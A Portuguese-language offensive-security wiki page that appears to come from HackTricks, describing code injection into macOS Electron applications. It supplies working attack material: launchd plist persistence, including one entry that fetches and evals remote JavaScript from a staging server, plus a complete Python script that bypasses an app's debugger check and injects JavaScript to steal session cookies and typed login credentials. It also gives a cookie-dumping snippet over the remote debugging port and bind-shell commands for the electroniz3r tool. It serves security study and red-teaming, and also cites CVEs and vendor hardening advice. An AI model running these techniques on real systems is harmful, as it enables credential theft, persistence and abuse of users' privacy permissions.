# <span class="translation-source-anchor" id="macos-electron-applications-injection"></span>Injeção em aplicativos Electron no macOS

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="basic-information"></span>Informações básicas

Se você não sabe o que é Electron, pode encontrar [**muitas informações aqui**](../../../desktop-application-security/electron-desktop-apps/#rce-xss--contextisolation). Mas, por enquanto, basta saber que o Electron executa **node**.\
E o node tem alguns **parâmetros** e **variáveis de ambiente** que podem ser usados para **fazê-lo executar outro código** , além do arquivo indicado.

Para saber mais sobre o pré-requisito de gravação local multiplataforma e os caminhos ASAR/V8 snapshot, consulte [Injeção de código local no Electron e adulteração de snapshots](../../../desktop-application-security/electron-desktop-apps/electron-local-code-injection-and-snapshot-tampering.md).

### <span class="translation-source-anchor" id="electron-fuses"></span>Fusíveis do Electron

[**Electron Fuses**](https://www.electronjs.org/docs/latest/tutorial/fuses) são configurações definidas no momento da compilação no binário do Electron. Elas controlam recursos opcionais em tempo de execução e o carregamento do código da aplicação. Sua proteção depende da configuração da aplicação empacotada.<sup>[[1]](#references)</sup>

- **`RunAsNode`**: se desativado, impede o uso da variável de ambiente **`ELECTRON_RUN_AS_NODE`** para injetar código.
- **`EnableNodeCliInspectArguments`**: se desativado, parâmetros como `--inspect` e `--inspect-brk` não serão respeitados. Isso evita essa forma de injetar código.
- **`EnableEmbeddedAsarIntegrityValidation`**: habilita a **validação em tempo de execução do Electron** de `app.asar`, não uma verificação da assinatura do arquivo pelo macOS. O Electron verifica o cabeçalho em relação ao hash fornecido durante o empacotamento e encerra se o hash esperado estiver ausente ou não corresponder.<sup>[[11]](#references)</sup>
- **`OnlyLoadAppFromAsar`**: restringe a resolução do ponto de entrada da aplicação a **`app.asar`**, removendo as alternativas **`app`** e **`default_app.asar`** . Em conjunto com a integridade do ASAR, isso protege o caminho de busca do código da aplicação. Isso não é uma garantia que abranja todos os mecanismos de carregamento de código em tempo de execução.<sup>[[1]](#references)[[11]](#references)</sup>
- **`LoadBrowserProcessSpecificV8Snapshot`**: se ativado, o processo do navegador usa o arquivo chamado `browser_v8_context_snapshot.bin` para o snapshot V8.

Outro fusível interessante que não impede a injeção de código é:

- **EnableCookieEncryption**: se ativado, o armazenamento de cookies no disco é criptografado usando chaves criptográficas do sistema operacional.

### <span class="translation-source-anchor" id="checking-electron-fuses"></span>Verificando os fusíveis do Electron

Você pode **verificar esses indicadores** em um aplicativo com:

```bash
npx @electron/fuses read --app /Applications/Slack.app

Analyzing app: Slack.app
Fuse Version: v1
  RunAsNode is Disabled
  EnableCookieEncryption is Enabled
  EnableNodeOptionsEnvironmentVariable is Disabled
  EnableNodeCliInspectArguments is Disabled
  EnableEmbeddedAsarIntegrityValidation is Enabled
  OnlyLoadAppFromAsar is Enabled
  LoadBrowserProcessSpecificV8Snapshot is Disabled
```

### <span class="translation-source-anchor" id="modifying-electron-fuses"></span>Modificando os fusíveis do Electron

Como a [**documentação menciona**](https://www.electronjs.org/docs/latest/tutorial/fuses#runasnode), a configuração dos **fusíveis do Electron** é feita dentro do **binário do Electron** , que contém em algum lugar a string **`dL7pKGdnNz796PbbjQWNKmHXBZaB9tsX`**.<sup>[[1]](#references)</sup>

Em aplicativos macOS, isso normalmente fica em `application.app/Contents/Frameworks/Electron Framework.framework/Electron Framework`

```bash
grep -R "dL7pKGdnNz796PbbjQWNKmHXBZaB9tsX" Slack.app/
Binary file Slack.app//Contents/Frameworks/Electron Framework.framework/Versions/A/Electron Framework matches
```

Você poderia carregar este arquivo em [https://hexed.it/](https://hexed.it/) e procurar a string anterior. Após essa string, você verá em ASCII um número "0" ou "1" indicando se cada fuse está desativado ou ativado. Basta modificar o código hexadecimal (`0x30` é `0` e `0x31` é `1`) para **modificar os valores dos fuses**.

<figure><img src="../../../images/image (34).png" alt=""><figcaption></figcaption></figure>

Observe que, se você tentar **sobrescrever** o **binário do `Electron Framework`** dentro de um aplicativo com esses bytes modificados, o app não será executado.

## <span class="translation-source-anchor" id="rce-adding-code-to-electron-applications"></span>RCE adicionando código a aplicativos Electron

Pode haver **arquivos JS/HTML externos** usados por um aplicativo Electron, então um invasor poderia injetar código nesses arquivos, cuja assinatura não seria verificada, e executar código arbitrário no contexto do app.

> [!CAUTION]
> No entanto, no momento, há 2 limitações:
>
> - A permissão **`kTCCServiceSystemPolicyAppBundles`** é **necessária** para modificar um app, portanto, por padrão, isso não é mais possível.
> - **`EnableEmbeddedAsarIntegrityValidation`** e **`OnlyLoadAppFromAsar`** são configurações no **binário do Electron**, não propriedades do arquivo ASAR. Ambas ficam **desativadas por padrão** no Electron. O distribuidor do aplicativo precisa ativá-las durante o empacotamento; verifique a compilação real em vez de presumir que estão ativadas.<sup>[[1]](#references)</sup>
>
> Tornando esse caminho de ataque mais complicado (ou impossível).

Observe que é possível contornar o requisito de **`kTCCServiceSystemPolicyAppBundles`** copiando o aplicativo para outro diretório (como **`/tmp`**), renomeando a pasta **`app.app/Contents`** para **`app.app/NotCon`**, **modificando** o arquivo **asar** com seu código **malicioso** , renomeando-o de volta para **`app.app/Contents`** e executando-o.<sup>[[5]](#references)</sup>

Você pode descompactar o código do arquivo asar com:

```bash
npx asar extract app.asar app-decomp
```

E compactá-lo novamente após modificá-lo com:

```bash
npx asar pack app-decomp app-new.asar
```

## <span class="translation-source-anchor" id="rce-with-electron_run_as_node"></span>RCE com ELECTRON_RUN_AS_NODE

De acordo com [**a documentação**](https://www.electronjs.org/docs/latest/api/environment-variables#electron_run_as_node), se essa variável de ambiente estiver definida, o processo será iniciado como um processo Node.js normal.<sup>[[6]](#references)</sup>

```bash
# Run this
ELECTRON_RUN_AS_NODE=1 /Applications/Discord.app/Contents/MacOS/Discord
# Then from the nodeJS console execute:
require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator')
```

> [!CAUTION]
> Se o fuse **`RunAsNode`** estiver desativado, a variável de ambiente **`ELECTRON_RUN_AS_NODE`** será ignorada, e isso não funcionará.

### <span class="translation-source-anchor" id="injection-from-the-app-plist"></span>Injeção a partir do plist do aplicativo

Como [**proposto aqui**](https://www.trustedsec.com/blog/macos-injection-via-third-party-frameworks/), você poderia abusar dessa variável de ambiente em um plist para manter a persistência:<sup>[[2]](#references)</sup>

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>EnvironmentVariables</key>
    <dict>
           <key>ELECTRON_RUN_AS_NODE</key>
           <string>true</string>
    </dict>
    <key>Label</key>
    <string>com.xpnsec.hideme</string>
    <key>ProgramArguments</key>
    <array>
        <string>/Applications/Slack.app/Contents/MacOS/Slack</string>
        <string>-e</string>
        <string>const { spawn } = require("child_process"); spawn("osascript", ["-l","JavaScript","-e","eval(ObjC.unwrap($.NSString.alloc.initWithDataEncoding( $.NSData.dataWithContentsOfURL( $.NSURL.URLWithString('http://stagingserver/apfell.js')), $.NSUTF8StringEncoding)));"]);</string>
    </array>
    <key>RunAtLoad</key>
    <true/>
</dict>
</plist>
```

## <span class="translation-source-anchor" id="rce-with-node_options"></span>RCE com `NODE_OPTIONS`

Você pode armazenar o payload em outro arquivo e executá-lo:

```bash
# Content of /tmp/payload.js
require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator');

# Execute
NODE_OPTIONS="--require /tmp/payload.js" ELECTRON_RUN_AS_NODE=1 /Applications/Discord.app/Contents/MacOS/Discord
```

> [!CAUTION]
> Se o fuse **`EnableNodeOptionsEnvironmentVariable`** estiver **desativado**, o app **ignorará** a variável de ambiente **NODE_OPTIONS** ao ser iniciado, a menos que a variável de ambiente **`ELECTRON_RUN_AS_NODE`** esteja definida, que também será **ignorada** se o fuse **`RunAsNode`** estiver desativado.
>
> Se você não definir **`ELECTRON_RUN_AS_NODE`** , encontrará o **erro**: `Most NODE_OPTIONs are not supported in packaged apps. See documentation for more details.`

### <span class="translation-source-anchor" id="injection-from-the-app-plist-1"></span>Injeção a partir do plist do aplicativo

Você pode abusar dessa variável de ambiente em um plist para manter a persistência adicionando estas chaves:

```xml
<dict>
    <key>EnvironmentVariables</key>
    <dict>
           <key>ELECTRON_RUN_AS_NODE</key>
           <string>true</string>
           <key>NODE_OPTIONS</key>
           <string>--require /tmp/payload.js</string>
    </dict>
    <key>Label</key>
    <string>com.hacktricks.hideme</string>
    <key>RunAtLoad</key>
    <true/>
</dict>
```

## <span class="translation-source-anchor" id="rce-with-inspecting"></span>RCE por inspeção

De acordo com [**isto**](https://medium.com/@metnew/why-electron-apps-cant-store-your-secrets-confidentially-inspect-option-a49950d6d51f), se você executar um aplicativo Electron com sinalizadores como **`--inspect`**, **`--inspect-brk`** e **`--remote-debugging-port`**, uma **porta de depuração ficará aberta** para que você possa se conectar a ela (por exemplo, pelo Chrome em `chrome://inspect`) e poderá **injetar código nela** ou até iniciar novos processos.<sup>[[7]](#references)</sup>\
Por exemplo:

```bash
/Applications/Signal.app/Contents/MacOS/Signal --inspect=9229
# Connect to it using chrome://inspect and execute a calculator with:
require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator')
```

Nesta [**publicação do blog**](https://hackerone.com/reports/1274695), essa depuração é abusada para fazer o Chrome sem interface **baixar arquivos arbitrários em locais arbitrários**.<sup>[[8]](#references)</sup>

> [!TIP]
> Se um aplicativo tiver um método próprio para verificar se variáveis de ambiente ou parâmetros como `--inspect` estão definidos, você pode tentar **contornar** essa verificação em tempo de execução usando o argumento `--inspect-brk`, que vai **interromper a execução** no início do aplicativo e permitir executar uma evasão (por exemplo, substituindo os argumentos ou as variáveis de ambiente do processo atual).

O exemplo a seguir foi um exploit em que, monitorando e executando o aplicativo com o parâmetro `--inspect-brk`, foi possível contornar a proteção personalizada que ele tinha (substituindo os parâmetros do processo para remover `--inspect-brk`) e, em seguida, injetar um payload JS para extrair cookies e credenciais do aplicativo:

```python
import asyncio
import websockets
import json
import requests
import os
import psutil
from time import sleep

INSPECT_URL = None
CONT = 0
CONTEXT_ID = None
NAME = None
UNIQUE_ID = None

JS_PAYLOADS = """
var { webContents } = require('electron');
var fs = require('fs');

var wc = webContents.getAllWebContents()[0]


function writeToFile(filePath, content) {
    const data = typeof content === 'string' ? content : JSON.stringify(content, null, 2);

    fs.writeFile(filePath, data, (err) => {
        if (err) {
            console.error(`Error writing to file ${filePath}:`, err);
        } else {
            console.log(`File written successfully at ${filePath}`);
        }
    });
}

function get_cookies() {
    intervalIdCookies = setInterval(() => {
        console.log("Checking cookies...");
        wc.session.cookies.get({})
        .then((cookies) => {
            tokenCookie = cookies.find(cookie => cookie.name === "token");
            if (tokenCookie){
                writeToFile("/tmp/cookies.txt", cookies);
                clearInterval(intervalIdCookies);
                wc.executeJavaScript(`alert("Cookies stolen and written to /tmp/cookies.txt")`);
            }
        })
    }, 1000);
}

function get_creds() {
    in_location = false;
    intervalIdCreds = setInterval(() => {
        if (wc.mainFrame.url.includes("https://www.victim.com/account/login")) {
            in_location = true;
            console.log("Injecting creds logger...");
            wc.executeJavaScript(`
                (function() {
                    email = document.getElementById('login_email_id');
                    password = document.getElementById('login_password_id');
                    if (password && email) {
                        return email.value+":"+password.value;
                    }
                })();
            `).then(result => {
                writeToFile("/tmp/victim_credentials.txt", result);
            })
        }
        else if (in_location) {
            wc.executeJavaScript(`alert("Creds stolen and written to /tmp/victim_credentials.txt")`);
            clearInterval(intervalIdCreds);
        }
    }, 10); // Check every 10ms
    setTimeout(() => clearInterval(intervalId), 20000); // Stop after 20 seconds
}

get_cookies();
get_creds();
console.log("Payloads injected");
"""

async def get_debugger_url():
    """
    Fetch the local inspector's WebSocket URL from the JSON endpoint.
    Assumes there's exactly one debug target. 
    """
    global INSPECT_URL

    url = "http://127.0.0.1:9229/json"
    response = requests.get(url)
    data = response.json()
    if not data:
        raise RuntimeError("No debug targets found on port 9229.")
    # data[0] should contain an object with "webSocketDebuggerUrl"
    ws_url = data[0].get("webSocketDebuggerUrl")
    if not ws_url:
        raise RuntimeError("webSocketDebuggerUrl not found in inspector data.")
    INSPECT_URL = ws_url


async def monitor_victim():
    print("Monitoring victim process...")
    found = False
    while not found:
        sleep(1)  # Check every second
        for process in psutil.process_iter(attrs=['pid', 'name']):
            try:
                # Check if the process name contains "victim"
                if process.info['name'] and 'victim' in process.info['name']:
                    found = True
                    print(f"Found victim process (PID: {process.info['pid']}). Terminating...")
                    os.kill(process.info['pid'], 9)  # Force kill the process
            except (psutil.NoSuchProcess, psutil.AccessDenied, psutil.ZombieProcess):
                # Handle processes that might have terminated or are inaccessible
                pass
    os.system("open /Applications/victim.app --args --inspect-brk")

async def bypass_protections():
    global CONTEXT_ID, NAME, UNIQUE_ID
    print(f"Connecting to {INSPECT_URL} ...")

    async with websockets.connect(INSPECT_URL) as ws:
        data = await send_cmd(ws, "Runtime.enable", get_first=True)
        CONTEXT_ID = data["params"]["context"]["id"]
        NAME = data["params"]["context"]["name"]
        UNIQUE_ID = data["params"]["context"]["uniqueId"]
        
        sleep(1)

        await send_cmd(ws, "Debugger.enable", {"maxScriptsCacheSize": 10000000})

        await send_cmd(ws, "Profiler.enable")

        await send_cmd(ws, "Debugger.setBlackboxPatterns", {"patterns": ["/node_modules/|/browser_components/"], "skipAnonnymous": False})

        await send_cmd(ws, "Runtime.runIfWaitingForDebugger")

        await send_cmd(ws, "Runtime.executionContextCreated", get_first=False, params={"context": {"id": CONTEXT_ID, "origin": "", "name": NAME, "uniqueId": UNIQUE_ID, "auxData": {"isDefault": True}}})

        code_to_inject = """process['argv'] = ['/Applications/victim.app/Contents/MacOS/victim']"""
        await send_cmd(ws, "Runtime.evaluate", get_first=False, params={"expression": code_to_inject, "uniqueContextId":UNIQUE_ID})
        print("Injected code to bypass protections")


async def js_payloads():
    global CONT, CONTEXT_ID, NAME, UNIQUE_ID

    print(f"Connecting to {INSPECT_URL} ...")

    async with websockets.connect(INSPECT_URL) as ws:
        data = await send_cmd(ws, "Runtime.enable", get_first=True)
        CONTEXT_ID = data["params"]["context"]["id"]
        NAME = data["params"]["context"]["name"]
        UNIQUE_ID = data["params"]["context"]["uniqueId"]
        await send_cmd(ws, "Runtime.compileScript", get_first=False, params={"expression":JS_PAYLOADS,"sourceURL":"","persistScript":False,"executionContextId":1})
        await send_cmd(ws, "Runtime.evaluate", get_first=False, params={"expression":JS_PAYLOADS,"objectGroup":"console","includeCommandLineAPI":True,"silent":False,"returnByValue":False,"generatePreview":True,"userGesture":False,"awaitPromise":False,"replMode":True,"allowUnsafeEvalBlockedByCSP":True,"uniqueContextId":UNIQUE_ID})



async def main():
    await monitor_victim()
    sleep(3)
    await get_debugger_url()
    await bypass_protections()

    sleep(7)

    await js_payloads()
    


async def send_cmd(ws, method, get_first=False, params={}):
    """
    Send a command to the inspector and read until we get a response with matching "id".
    """
    global CONT

    CONT += 1

    # Send the command
    await ws.send(json.dumps({"id": CONT, "method": method, "params": params}))
    sleep(0.4)

    # Read messages until we get our command result
    while True:
        response = await ws.recv()
        data = json.loads(response)

        # Print for debugging
        print(f"[{method} / {CONT}] ->", data)

        if get_first:
            return data

        # If this message is a response to our command (by matching "id"), break
        if data.get("id") == CONT:
            return data

        # Otherwise it's an event or unrelated message; keep reading

if __name__ == "__main__":
    asyncio.run(main())
```

> [!CAUTION]
> Se o fuse **`EnableNodeCliInspectArguments`** estiver desativado, o aplicativo **ignorará os parâmetros do Node** (como `--inspect`) ao ser iniciado, a menos que a variável de ambiente **`ELECTRON_RUN_AS_NODE`** esteja definida, que também será **ignorada** se o fuse **`RunAsNode`** estiver desativado.
>
> No entanto, ainda seria possível usar o **parâmetro do Electron `--remote-debugging-port=9229`** , mas o payload anterior não funcionará para executar outros processos.

Usando o parâmetro **`--remote-debugging-port=9222`** , é possível roubar algumas informações do aplicativo Electron, como o **histórico** (com comandos GET) ou os **cookies** do navegador (pois eles são **descriptografados** dentro do navegador e há um **endpoint JSON** que os fornece).

Você pode aprender como fazer isso [**aqui**](https://posts.specterops.io/hands-in-the-cookie-jar-dumping-cookies-with-chromiums-remote-debugger-port-34c4f468844e) e [**aqui**](https://slyd0g.medium.com/debugging-cookie-dumping-failures-with-chromiums-remote-debugger-8a4c4d19429f) e usar a ferramenta automática [WhiteChocolateMacademiaNut](https://github.com/slyd0g/WhiteChocolateMacademiaNut) ou um script simples como:<sup>[[9]](#references)[[10]](#references)</sup>

```python
import websocket
ws = websocket.WebSocket()
ws.connect("ws://localhost:9222/devtools/page/85976D59050BFEFDBA48204E3D865D00", suppress_origin=True)
ws.send('{\"id\": 1, \"method\": \"Network.getAllCookies\"}')
print(ws.recv()
```



### <span class="translation-source-anchor" id="injection-from-the-app-plist-2"></span>Injeção a partir do plist do aplicativo

Você pode abusar dessa variável de ambiente em um plist para manter a persistência adicionando estas chaves:

```xml
<dict>
    <key>ProgramArguments</key>
    <array>
        <string>/Applications/Slack.app/Contents/MacOS/Slack</string>
        <string>--inspect</string>
    </array>
    <key>Label</key>
    <string>com.hacktricks.hideme</string>
    <key>RunAtLoad</key>
    <true/>
</dict>
```

## <span class="translation-source-anchor" id="tcc-bypass-abusing-older-versions"></span>Contorno do TCC explorando versões antigas

> [!TIP]
> O daemon TCC do macOS não verifica a versão executada do aplicativo. Portanto, se você **não conseguir injetar código em um aplicativo Electron** usando qualquer uma das técnicas anteriores, poderá baixar uma versão anterior do APP e injetar código nela, pois ela ainda terá os privilégios do TCC (a menos que o Trust Cache impeça isso).

## <span class="translation-source-anchor" id="run-non-js-code"></span>Executar código que não seja JavaScript

As técnicas anteriores permitem executar **código JS no processo da aplicação Electron**. No entanto, lembre-se de que os **processos filhos são executados no mesmo perfil de sandbox** que a aplicação principal e **herdam as respetivas permissões TCC**.\
Assim, se quiser abusar dos direitos de acesso à câmara ou ao microfone, por exemplo, pode simplesmente **executar outro binário a partir do processo**.

## <span class="translation-source-anchor" id="notable-electron-macos-vulnerabilities-2023-2024"></span>Vulnerabilidades notáveis do Electron no macOS (2023–2024)

### <span class="translation-source-anchor" id="cve-2023-44402--asar-integrity-bypass"></span>CVE-2023-44402 – Contorno da integridade do ASAR

O Electron ≤22.3.23 e várias versões de pré-lançamento da 23 à 27 permitiam que um atacante com acesso de escrita à pasta `.app/Contents/Resources` contornasse os fuses `embeddedAsarIntegrityValidation` **e** `onlyLoadAppFromAsar`. O erro consistia numa *confusão de tipo de ficheiro* no verificador de integridade, que permitia carregar um **diretório preparado com o nome `app.asar`** em vez do arquivo validado. Assim, qualquer JavaScript colocado nesse diretório era executado quando a aplicação era iniciada. Por isso, até os fornecedores que tinham seguido as recomendações de reforço da segurança e ativado ambos os fuses continuavam vulneráveis no macOS.<sup>[[3]](#references)</sup>

Versões corrigidas do Electron: **22.3.24**, **24.8.3**, **25.8.1**, **26.2.1** e **27.0.0-alpha.7**. Os atacantes que encontrem uma aplicação a executar uma versão antiga podem substituir `Contents/Resources/app.asar` pelo seu próprio diretório para executar código com os direitos TCC da aplicação.<sup>[[3]](#references)</sup> 

### <span class="translation-source-anchor" id="2024-runasnode--enablenodecliinspectarguments-cve-cluster"></span>Cluster de CVEs de 2024 «RunAsNode» / «enableNodeCliInspectArguments»

Em janeiro de 2024, uma série de CVEs (CVE-2024-23738 a CVE-2024-23743) destacou que muitas aplicações Electron são distribuídas com os fuses **RunAsNode** e **EnableNodeCliInspectArguments** ainda ativados. Assim, um atacante local pode reiniciar o programa com a variável de ambiente `ELECTRON_RUN_AS_NODE=1` ou opções como `--inspect-brk` para o transformar num processo Node.js *genérico* e herdar todas as permissões de sandbox e TCC da aplicação.<sup>[[4]](#references)</sup>

Embora a equipa do Electron tenha contestado a classificação de «crítica» e observado que o atacante já precisa de conseguir executar código localmente, o problema continua a ser valioso durante a fase pós-exploração, porque transforma qualquer pacote vulnerável do Electron num binário de *aproveitamento de ferramentas já existentes no sistema* que pode, por exemplo, ler os Contactos, as Fotografias ou outros recursos sensíveis aos quais a aplicação de ambiente de trabalho já tinha obtido acesso.<sup>[[4]](#references)</sup>

Recomendações de defesa dos responsáveis pela manutenção do Electron:<sup>[[4]](#references)</sup>

* Desative os fuses `RunAsNode` e `EnableNodeCliInspectArguments` nas versões de produção.
* Se a sua aplicação precisar legitimamente de um processo auxiliar Node.js, utilize a API mais recente **UtilityProcess** em vez de voltar a ativar esses fuses. 

## <span class="translation-source-anchor" id="automatic-injection"></span>Injeção automática

- [**electroniz3r**](https://github.com/r3ggi/electroniz3r)

A ferramenta [**electroniz3r**](https://github.com/r3ggi/electroniz3r) pode ser facilmente utilizada para **encontrar aplicações Electron vulneráveis** instaladas e injetar código nelas. Esta ferramenta tentará utilizar a técnica **`--inspect`** :<sup>[[5]](#references)</sup>

É necessário compilá-la e pode utilizá-la assim:

```bash
# Find electron apps
./electroniz3r list-apps

╔══════════════════════════════════════════════════════════════════════════════════════════════════════╗
║    Bundle identifier                      │       Path                                               ║
╚──────────────────────────────────────────────────────────────────────────────────────────────────────╝
com.microsoft.VSCode                         /Applications/Visual Studio Code.app
org.whispersystems.signal-desktop            /Applications/Signal.app
org.openvpn.client.app                       /Applications/OpenVPN Connect/OpenVPN Connect.app
com.neo4j.neo4j-desktop                      /Applications/Neo4j Desktop.app
com.electron.dockerdesktop                   /Applications/Docker.app/Contents/MacOS/Docker Desktop.app
org.openvpn.client.app                       /Applications/OpenVPN Connect/OpenVPN Connect.app
com.github.GitHubClient                      /Applications/GitHub Desktop.app
com.ledger.live                              /Applications/Ledger Live.app
com.postmanlabs.mac                          /Applications/Postman.app
com.tinyspeck.slackmacgap                    /Applications/Slack.app
com.hnc.Discord                              /Applications/Discord.app

# Check if an app has vulenrable fuses vulenrable
## It will check it by launching the app with the param "--inspect" and checking if the port opens
/electroniz3r verify "/Applications/Discord.app"

/Applications/Discord.app started the debug WebSocket server
The application is vulnerable!
You can now kill the app using `kill -9 57739`

# Get a shell inside discord
## For more precompiled-scripts check the code
./electroniz3r inject "/Applications/Discord.app" --predefined-script bindShell

/Applications/Discord.app started the debug WebSocket server
The webSocketDebuggerUrl is: ws://127.0.0.1:13337/8e0410f0-00e8-4e0e-92e4-58984daf37e5
Shell binding requested. Check `nc 127.0.0.1 12345`
```

- [https://github.com/boku7/Loki](https://github.com/boku7/Loki)

O Loki foi concebido para instalar backdoors em aplicações Electron, substituindo os ficheiros JavaScript das aplicações pelos ficheiros JavaScript de comando e controlo do Loki.

## <span class="translation-source-anchor" id="references"></span>Referências

- [1] [Fusíveis do Electron](https://www.electronjs.org/docs/latest/tutorial/fuses)
- [2] [Injeção no macOS por meio de frameworks de terceiros - TrustedSec](https://www.trustedsec.com/blog/macos-injection-via-third-party-frameworks)
- [3] [Contorno da integridade do ASAR por confusão de tipo de arquivo (GHSA-7m48-wc93-9g85)](https://github.com/electron/electron/security/advisories/GHSA-7m48-wc93-9g85)
- [4] [Declaração sobre CVEs de 'runAsNode' - Electron](https://www.electronjs.org/blog/statement-run-as-node-cves)
- [5] [DEF CON 31 - ELECTRONizando a privacidade do macOS: uma nova arma no seu arsenal de red teaming - Wojciech Reguła](https://m.youtube.com/watch?v=VWQY5R2A6X8)
- [6] [Variáveis de ambiente | Electron](https://www.electronjs.org/docs/latest/api/environment-variables#electron_run_as_node)
- [7] [Por que os apps Electron não conseguem armazenar seus segredos de forma confidencial: opção --inspect](https://medium.com/@metnew/why-electron-apps-cant-store-your-secrets-confidentially-inspect-option-a49950d6d51f)
- [8] [Relatório HackerOne nº 1274695 - depuração do Electron abusada para baixar arquivos arbitrários](https://hackerone.com/reports/1274695)
- [9] [Mãos no pote de biscoitos: extraindo cookies pela porta do depurador remoto do Chromium - SpecterOps](https://posts.specterops.io/hands-in-the-cookie-jar-dumping-cookies-with-chromiums-remote-debugger-port-34c4f468844e)
- [10] [Depuração de falhas na extração de cookies com o depurador remoto do Chromium - slyd0g](https://slyd0g.medium.com/debugging-cookie-dumping-failures-with-chromiums-remote-debugger-8a4c4d19429f)
- [11] [Integridade ASAR - Electron](https://www.electronjs.org/docs/latest/tutorial/asar-integrity)

{{#include ../../../banners/hacktricks-training.md}}
